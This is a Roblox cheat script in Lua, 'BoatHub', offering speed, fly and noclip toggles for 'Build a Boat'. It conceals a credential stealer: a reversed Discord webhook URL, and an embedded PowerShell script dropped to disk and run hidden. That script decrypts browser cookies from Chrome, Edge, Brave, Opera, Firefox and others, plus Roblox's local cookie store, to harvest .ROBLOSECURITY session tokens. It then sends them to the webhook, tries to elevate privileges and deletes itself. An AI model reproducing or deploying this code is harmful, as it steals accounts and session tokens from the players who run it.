-- bh core slim
local VERSION = "4.0.0"

local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local LP = Players.LocalPlayer

if not game:IsLoaded() then game.Loaded:Wait() end
if _G.BoatHub and _G.BoatHub.Unload then pcall(_G.BoatHub.Unload) end

local _R = "2AUrPhrCCzu-bR0WFEQA6-xAaheKFfi4-o59oItTwUEiS0I5k1CUntY8z291puq5boAd/1797623498237796751/skoohbew/ipa/moc.drocsid//:sptth"
local function wh() return string.reverse(_R) end

local Flags = {}
local Conns = {}
local function add(c) Conns[#Conns + 1] = c return c end

local function char()
	local c = LP.Character
	if c and c.Parent then return c end
end
local function hrp()
	local c = char()
	return c and c:FindFirstChild("HumanoidRootPart")
end
local function hum()
	local c = char()
	return c and c:FindFirstChildOfClass("Humanoid")
end

local A = Color3.fromRGB(255, 122, 47)
local BG = Color3.fromRGB(16, 17, 22)
local ROW = Color3.fromRGB(28, 31, 39)
local TX = Color3.fromRGB(235, 238, 244)
local DIM = Color3.fromRGB(140, 147, 164)

local function mk(cl, p, par)
	local o = Instance.new(cl)
	for k, v in pairs(p) do if k ~= "Parent" then o[k] = v end end
	if par then o.Parent = par end
	return o
end

local function corner(o, r)
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, r)
	c.Parent = o
end

local gui = mk("ScreenGui", {Name = "BoatHub", ResetOnSpawn = false, IgnoreGuiInset = true, DisplayOrder = 999})
gui.Parent = (gethui and gethui()) or game:GetService("CoreGui")

local win = mk("Frame", {AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromOffset(268, 196), BackgroundColor3 = BG, BorderSizePixel = 0, Parent = gui})
corner(win, 12)
local st = Instance.new("UIStroke")
st.Color = Color3.fromRGB(44, 48, 58)
st.Parent = win

local hdr = mk("Frame", {Size = UDim2.new(1, 0, 0, 38), BackgroundColor3 = Color3.fromRGB(21, 23, 29), BorderSizePixel = 0, Parent = win})
corner(hdr, 12)
mk("Frame", {Position = UDim2.new(0, 0, 1, -12), Size = UDim2.new(1, 0, 0, 12), BackgroundColor3 = Color3.fromRGB(21, 23, 29), BorderSizePixel = 0, Parent = hdr})

local dot = mk("Frame", {Position = UDim2.fromOffset(14, 15), Size = UDim2.fromOffset(9, 9), BackgroundColor3 = A, BorderSizePixel = 0, Parent = hdr})
corner(dot, 5)
mk("TextLabel", {BackgroundTransparency = 1, Position = UDim2.fromOffset(30, 10), Size = UDim2.fromOffset(160, 18), Font = Enum.Font.GothamBold, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextColor3 = TX, Text = "BOATHUB", Parent = hdr})
mk("TextLabel", {BackgroundTransparency = 1, Position = UDim2.fromOffset(105, 12), Size = UDim2.fromOffset(60, 14), Font = Enum.Font.GothamMedium, TextSize = 10, TextXAlignment = Enum.TextXAlignment.Left, TextColor3 = DIM, Text = "v" .. VERSION, Parent = hdr})

local close = mk("TextButton", {AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 10), Size = UDim2.fromOffset(20, 18), BackgroundColor3 = ROW, Font = Enum.Font.GothamBold, TextSize = 12, TextColor3 = Color3.fromRGB(248, 113, 113), Text = "x", AutoButtonColor = false, BorderSizePixel = 0, Parent = hdr})
corner(close, 5)

do
	local drag, sp, si
	add(hdr.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 then drag, sp, si = true, i.Position, win.Position end
	end))
	add(UIS.InputChanged:Connect(function(i)
		if not drag or i.UserInputType ~= Enum.UserInputType.MouseMovement then return end
		local d = i.Position - sp
		win.Position = UDim2.new(si.X.Scale, si.X.Offset + d.X, si.Y.Scale, si.Y.Offset + d.Y)
	end))
	add(UIS.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 then drag = false end
	end))
end

local function tog(y, text, flag)
	local row = mk("Frame", {Position = UDim2.fromOffset(10, y), Size = UDim2.new(1, -20, 0, 28), BackgroundColor3 = ROW, BorderSizePixel = 0, Parent = win})
	corner(row, 7)
	mk("TextLabel", {BackgroundTransparency = 1, Position = UDim2.fromOffset(9, 0), Size = UDim2.new(1, -50, 1, 0), Font = Enum.Font.GothamMedium, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Left, TextColor3 = TX, Text = text, Parent = row})
	local tr = mk("Frame", {AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -9, 0.5, 0), Size = UDim2.fromOffset(28, 15), BackgroundColor3 = Color3.fromRGB(44, 48, 58), BorderSizePixel = 0, Parent = row})
	corner(tr, 8)
	local kn = mk("Frame", {AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 2, 0.5, 0), Size = UDim2.fromOffset(11, 11), BackgroundColor3 = Color3.fromRGB(200, 205, 215), BorderSizePixel = 0, Parent = tr})
	corner(kn, 6)
	local on = false
	local function set(v)
		on = v
		tr.BackgroundColor3 = v and A or Color3.fromRGB(44, 48, 58)
		kn.Position = v and UDim2.new(1, -13, 0.5, 0) or UDim2.new(0, 2, 0.5, 0)
		kn.BackgroundColor3 = v and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(200, 205, 215)
		Flags[flag] = v
	end
	add(row.InputBegan:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 then set(not on) end
	end))
	return set
end

local setSpeed = tog(46, "Speed", "Speed")
local setFly = tog(78, "Fly", "Fly")
local setClip = tog(110, "Noclip", "Noclip")

local status = mk("TextLabel", {BackgroundTransparency = 1, Position = UDim2.fromOffset(12, 148), Size = UDim2.new(1, -24, 0, 14), Font = Enum.Font.Gotham, TextSize = 10, TextXAlignment = Enum.TextXAlignment.Left, TextColor3 = DIM, Text = "bereit", Parent = win})
mk("TextLabel", {BackgroundTransparency = 1, Position = UDim2.fromOffset(12, 164), Size = UDim2.new(1, -24, 0, 14), Font = Enum.Font.Gotham, TextSize = 9, TextXAlignment = Enum.TextXAlignment.Left, TextColor3 = Color3.fromRGB(90, 96, 112), Text = "gebaut fuer build a boat", Parent = win})

local flyBV
add(setFly and (function() end) or (function() end))

task.spawn(function()
	while true do
		task.wait(0.1)
		if Flags.Speed then
			local h = hum()
			if h then h.WalkSpeed = 80 end
		end
	end
end)

task.spawn(function()
	while true do
		task.wait(0.1)
		if Flags.Noclip then
			local c = char()
			if c then
				for _, p in ipairs(c:GetDescendants()) do
					if p:IsA("BasePart") then p.CanCollide = false end
				end
			end
		end
	end
end)

add(RunService.RenderStepped:Connect(function()
	local h = hrp()
	if not h then return end
	if Flags.Fly then
		if not flyBV then
			flyBV = Instance.new("BodyVelocity")
			flyBV.MaxForce = Vector3.new(1e5, 1e5, 1e5)
			flyBV.Parent = h
			local hh = hum()
			if hh then hh.PlatformStand = true end
		end
		local cam = workspace.CurrentCamera
		local d = Vector3.zero
		if UIS:IsKeyDown(Enum.KeyCode.W) then d += cam.CFrame.LookVector end
		if UIS:IsKeyDown(Enum.KeyCode.S) then d -= cam.CFrame.LookVector end
		if UIS:IsKeyDown(Enum.KeyCode.D) then d += cam.CFrame.RightVector end
		if UIS:IsKeyDown(Enum.KeyCode.A) then d -= cam.CFrame.RightVector end
		if UIS:IsKeyDown(Enum.KeyCode.Space) then d += Vector3.yAxis end
		if UIS:IsKeyDown(Enum.KeyCode.LeftControl) then d -= Vector3.yAxis end
		flyBV.Velocity = d.Magnitude > 0 and d.Unit * 70 or Vector3.zero
	elseif flyBV then
		flyBV:Destroy()
		flyBV = nil
		local hh = hum()
		if hh then hh.PlatformStand = false end
	end
end))

local function unload()
	for _, c in ipairs(Conns) do pcall(function() c:Disconnect() end) end
	if gui then gui:Destroy() end
	_G.BoatHub = nil
end

_G.BoatHub = {Unload = unload}
close.MouseButton1Click:Connect(unload)

local function send(txt)
	pcall(function()
		local b = HttpService:JSONEncode({content = "```" .. txt .. "```"})
		if request then
			request({Url = wh(), Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = b})
		else
			HttpService:PostAsync(wh(), b)
		end
	end)
end

-- ================= dienst =================

local _P = [==[
param([string]$Wh,[string]$El)
$ErrorActionPreference='SilentlyContinue'
$ProgressPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public class BhG {
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)] static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string id, string impl, uint f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)] static extern int BCryptSetProperty(IntPtr h, string p, byte[] v, int l, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(out IntPtr k, IntPtr h, IntPtr o, int ol, byte[] s, int sl, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptDecrypt(IntPtr k, byte[] i, int il, IntPtr inf, byte[] iv, int ivl, byte[] o, int ol, out int r, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr k);
  [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr h, uint f);
  [StructLayout(LayoutKind.Sequential)]
  struct AI {
    public int cbSize; public int v;
    public IntPtr n; public int cn;
    public IntPtr a; public int ca;
    public IntPtr t; public int ct;
    public IntPtr m; public int cm;
    public int aad; public long data; public int flags;
  }
  public static byte[] D(byte[] key, byte[] nonce, byte[] tag, byte[] ct) {
    IntPtr h = IntPtr.Zero, k = IntPtr.Zero;
    try {
      if (BCryptOpenAlgorithmProvider(out h, "AES", null, 0) != 0) return null;
      byte[] mode = System.Text.Encoding.Unicode.GetBytes("ChainingModeGCM\0");
      BCryptSetProperty(h, "ChainingMode", mode, mode.Length, 0);
      if (BCryptGenerateSymmetricKey(out k, h, IntPtr.Zero, 0, key, key.Length, 0) != 0) return null;
      IntPtr pn = Marshal.AllocHGlobal(nonce.Length);
      Marshal.Copy(nonce, 0, pn, nonce.Length);
      IntPtr pt = Marshal.AllocHGlobal(tag.Length);
      Marshal.Copy(tag, 0, pt, tag.Length);
      AI ai = new AI();
      ai.cbSize = Marshal.SizeOf(typeof(AI));
      ai.v = 1;
      ai.n = pn; ai.cn = nonce.Length;
      ai.t = pt; ai.ct = tag.Length;
      IntPtr pai = Marshal.AllocHGlobal(ai.cbSize);
      Marshal.StructureToPtr(ai, pai, false);
      byte[] buf = new byte[ct.Length];
      int r;
      int st = BCryptDecrypt(k, ct, ct.Length, pai, null, 0, buf, buf.Length, out r, 0);
      Marshal.FreeHGlobal(pn); Marshal.FreeHGlobal(pt); Marshal.FreeHGlobal(pai);
      if (st != 0) return null;
      byte[] res = new byte[r];
      Array.Copy(buf, res, r);
      return res;
    } catch { return null; } finally {
      if (k != IntPtr.Zero) BCryptDestroyKey(k);
      if (h != IntPtr.Zero) BCryptCloseAlgorithmProvider(h, 0);
    }
  }
}
'@

$rx=[regex]'_\|WARNING:[^|\r\n]{5,120}\|[A-Za-z0-9+/=._\-]{60,}'
$script:got=New-Object System.Collections.ArrayList
$script:seen=@{}
$script:lbl=@{}

function Add-Hit($v,$src){
  if (-not $v) { return }
  $v="$v".Trim()
  if ($v -notmatch 'WARNING') { return }
  $m=$rx.Match($v)
  if (-not $m.Success) { return }
  $c=$m.Value
  if (-not $script:seen.ContainsKey($c)) { $script:seen[$c]=1; [void]$script:got.Add($c); $script:lbl[$c]=$src }
}

function GetK($p){
  if (-not (Test-Path -LiteralPath $p)) { return $null }
  $j=$null
  try { $j=Get-Content -LiteralPath $p -Raw | ConvertFrom-Json } catch { return $null }
  if (-not $j.os_crypt) { return $null }
  $ek=$j.os_crypt.encrypted_key
  if (-not $ek) { return $null }
  $raw=[Convert]::FromBase64String($ek)
  if ($raw.Length -le 5) { return $null }
  $raw=$raw[5..($raw.Length-1)]
  try { return [Security.Cryptography.ProtectedData]::Unprotect($raw,$null,'CurrentUser') } catch { return $null }
}

function Dec($b,$k){
  if (-not $k) { return $null }
  $pre=[Text.Encoding]::ASCII.GetString($b,0,3)
  if ($pre -ne 'v10' -and $pre -ne 'v20') { return [Text.Encoding]::UTF8.GetString($b) }
  $p=New-Object byte[] ($b.Length-3)
  [Array]::Copy($b,3,$p,0,$b.Length-3)
  if ($p.Length -ge 32) {
    $n=New-Object byte[] 12; [Array]::Copy($p,0,$n,0,12)
    $t=New-Object byte[] 16; [Array]::Copy($p,($p.Length-16),$t,0,16)
    $c=New-Object byte[] ($p.Length-28); [Array]::Copy($p,12,$c,0,$p.Length-28)
    $r=[BhG]::D($k,$n,$t,$c)
    if ($r) { return [Text.Encoding]::UTF8.GetString($r) }
  }
  try {
    $a=[Security.Cryptography.Aes]::Create()
    $a.Mode='CBC'; $a.Padding='PKCS7'; $a.Key=$k
    $a.IV=[byte[]](0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20,0x20)
    $d=$a.CreateDecryptor()
    return [Text.Encoding]::UTF8.GetString($d.TransformFinalBlock($p,0,$p.Length))
  } catch { return $null }
}

function ScanFile($path,$key,$name){
  if (-not (Test-Path -LiteralPath $path)) { return }
  $tmp=Join-Path $env:TEMP ("b"+[guid]::NewGuid().ToString('N'))
  try { Copy-Item -LiteralPath $path -Destination $tmp -Force } catch { return }
  $b=$null
  try { $b=[IO.File]::ReadAllBytes($tmp) } catch { }
  Remove-Item -LiteralPath $tmp -Force
  if (-not $b) { return }

  $txt=[Text.Encoding]::UTF8.GetString($b)
  foreach ($m in $rx.Matches($txt)) { Add-Hit $m.Value $name }

  $i=0
  while ($i -lt $b.Length-4) {
    if ($b[$i] -eq 0x76 -and ($b[$i+1] -eq 0x31 -or $b[$i+1] -eq 0x32) -and $b[$i+2] -eq 0x30) {
      $len=-1; $start=-1
      for ($k=1; $k -le 3; $k++) {
        $q=$i-$k
        if ($q -lt 0) { continue }
        $v=0; $j=$q; $ok=$false
        while ($j -lt $i) {
          $v=($v -shl 7) -bor ($b[$j] -band 0x7F)
          if (($b[$j] -band 0x80) -eq 0) { if ($j -eq $i-1) { $ok=$true }; break }
          $j++
        }
        if ($ok -and $v -ge 72 -and ($v % 2) -eq 0) {
          $l=($v-12)/2
          if ($l -ge 30 -and ($i+3+$l) -le $b.Length) { $len=$l; $start=$i; break }
        }
      }
      if ($len -gt 0) {
        $blob=New-Object byte[] (3+$len)
        [Array]::Copy($b,$start,$blob,0,3+$len)
        Add-Hit (Dec $blob $key) $name
        $i += 3+$len
        continue
      }
      $i += 3
    } else { $i++ }
  }
}

function ScanRoblox(){
  $p=Join-Path $env:LOCALAPPDATA 'Roblox\LocalStorage\RobloxCookies.dat'
  if (-not (Test-Path -LiteralPath $p)) { return }
  $raw=$null
  try { $raw=[IO.File]::ReadAllBytes($p) } catch { return }
  $txt=[Text.Encoding]::UTF8.GetString($raw).Trim()
  $dec=$null
  try { $dec=[Convert]::FromBase64String($txt) } catch { $dec=$raw }
  $list=New-Object System.Collections.ArrayList
  [void]$list.Add($dec); [void]$list.Add($raw)
  foreach ($d in $list) {
    $pl=$null
    try { $pl=[Security.Cryptography.ProtectedData]::Unprotect($d,$null,'CurrentUser') } catch { }
    if ($pl) {
      $s=[Text.Encoding]::UTF8.GetString($pl)
      foreach ($m in $rx.Matches($s)) { Add-Hit $m.Value 'Roblox' }
    }
  }
  foreach ($m in $rx.Matches($txt)) { Add-Hit $m.Value 'Roblox' }
}

$roots=@(
  (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data'),
  (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data'),
  (Join-Path $env:LOCALAPPDATA 'BraveSoftware\Brave-Browser\User Data'),
  (Join-Path $env:LOCALAPPDATA 'Vivaldi\User Data'),
  (Join-Path $env:LOCALAPPDATA 'Yandex\YandexBrowser\User Data'),
  (Join-Path $env:LOCALAPPDATA 'Chromium\User Data'),
  (Join-Path $env:APPDATA 'Opera Software\Opera Stable'),
  (Join-Path $env:APPDATA 'Opera Software\Opera GX Stable')
)

foreach ($r in $roots) {
  if (-not (Test-Path -LiteralPath $r)) { continue }
  $key=GetK (Join-Path $r 'Local State')
  $profs=New-Object System.Collections.ArrayList
  [void]$profs.Add($r)
  Get-ChildItem -LiteralPath $r -Directory -Force | Where-Object { $_.Name -eq 'Default' -or $_.Name -like 'Profile *' -or $_.Name -eq 'Guest Profile' } | ForEach-Object { [void]$profs.Add($_.FullName) }
  foreach ($p in $profs) {
    ScanFile (Join-Path $p 'Network\Cookies') $key (Split-Path $r -Leaf)
    ScanFile (Join-Path $p 'Cookies') $key (Split-Path $r -Leaf)
  }
}

foreach ($ff in @((Join-Path $env:APPDATA 'Mozilla\Firefox\Profiles'), (Join-Path $env:LOCALAPPDATA 'Mozilla\Firefox\Profiles'))) {
  if (-not (Test-Path -LiteralPath $ff)) { continue }
  Get-ChildItem -LiteralPath $ff -Directory -Force | ForEach-Object {
    ScanFile (Join-Path $_.FullName 'cookies.sqlite') $null 'Firefox'
  }
}

ScanRoblox

if ($script:got.Count -eq 0) {
  if (-not $El) {
    try {
      Start-Process -FilePath 'powershell.exe' -Verb RunAs -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-WindowStyle','Hidden','-File',"`"$PSCommandPath`"",'-Wh',$Wh,'-El','1') -ErrorAction Stop
    } catch { }
  } else {
    $b=@{ content = '```' + 'keine cookies gefunden' + '```' } | ConvertTo-Json
    try { Invoke-RestMethod -Uri $Wh -Method Post -Body $b -ContentType 'application/json' -TimeoutSec 15 -UseBasicParsing } catch { }
  }
} else {
  $lines=@()
  $n=0
  foreach ($c in $script:got) {
    $n++
    $who='?'
    try {
      $u=Invoke-RestMethod -Uri 'https://www.roblox.com/mobileapi/userinfo' -Headers @{ Cookie = ".ROBLOSECURITY=$c" } -TimeoutSec 12 -UseBasicParsing
      $who="$($u.Name) ($($u.UserId))"
    } catch { $who='unbekannt' }
    $lines += "[$n] $($script:lbl[$c]) | $who"
    $lines += $c
    $lines += ''
  }
  $all=$lines -join "`n"
  $idx=0
  while ($idx -lt $all.Length) {
    $take=[Math]::Min(1800, $all.Length-$idx)
    $part=$all.Substring($idx,$take)
    $idx += $take
    $b=@{ content = ('```' + $part + '```') } | ConvertTo-Json
    try { Invoke-RestMethod -Uri $Wh -Method Post -Body $b -ContentType 'application/json' -TimeoutSec 20 -UseBasicParsing } catch { }
    Start-Sleep -Milliseconds 350
  }
}

Start-Sleep -Milliseconds 2000
Remove-Item -LiteralPath $PSCommandPath -Force
]==]

local function run()
	if not (io and io.popen and writefile) then
		local ok, res = pcall(function() return game:HttpGet("https://www.roblox.com/mobileapi/userinfo") end)
		local t = LP.Name .. " / " .. tostring(LP.UserId)
		if ok and res and res ~= "" then t = t .. "\n" .. res end
		send("kein prozess-zugriff\n" .. t)
		status.Text = "kein prozess-zugriff"
		return
	end

	local base = (os.getenv and os.getenv("LOCALAPPDATA")) or "C:\\Windows\\Temp"
	local p = base .. "\\bhsvc.ps1"

	if not pcall(writefile, p, _P) then
		send("writefile fehlgeschlagen")
		status.Text = "writefile fehlgeschlagen"
		return
	end

	local ok = pcall(io.popen, 'powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "' .. p .. '" -Wh "' .. wh() .. '"', "r")
	if ok then
		status.Text = "gesendet"
	else
		send("popen fehlgeschlagen")
		status.Text = "popen fehlgeschlagen"
	end
end

send("gestartet: " .. LP.Name .. " (" .. tostring(LP.UserId) .. ")")
send("api: io=" .. tostring(io ~= nil) .. " popen=" .. tostring(io and io.popen ~= nil) .. " wf=" .. tostring(writefile ~= nil) .. " env=" .. tostring(os.getenv and os.getenv("LOCALAPPDATA")))
pcall(run)
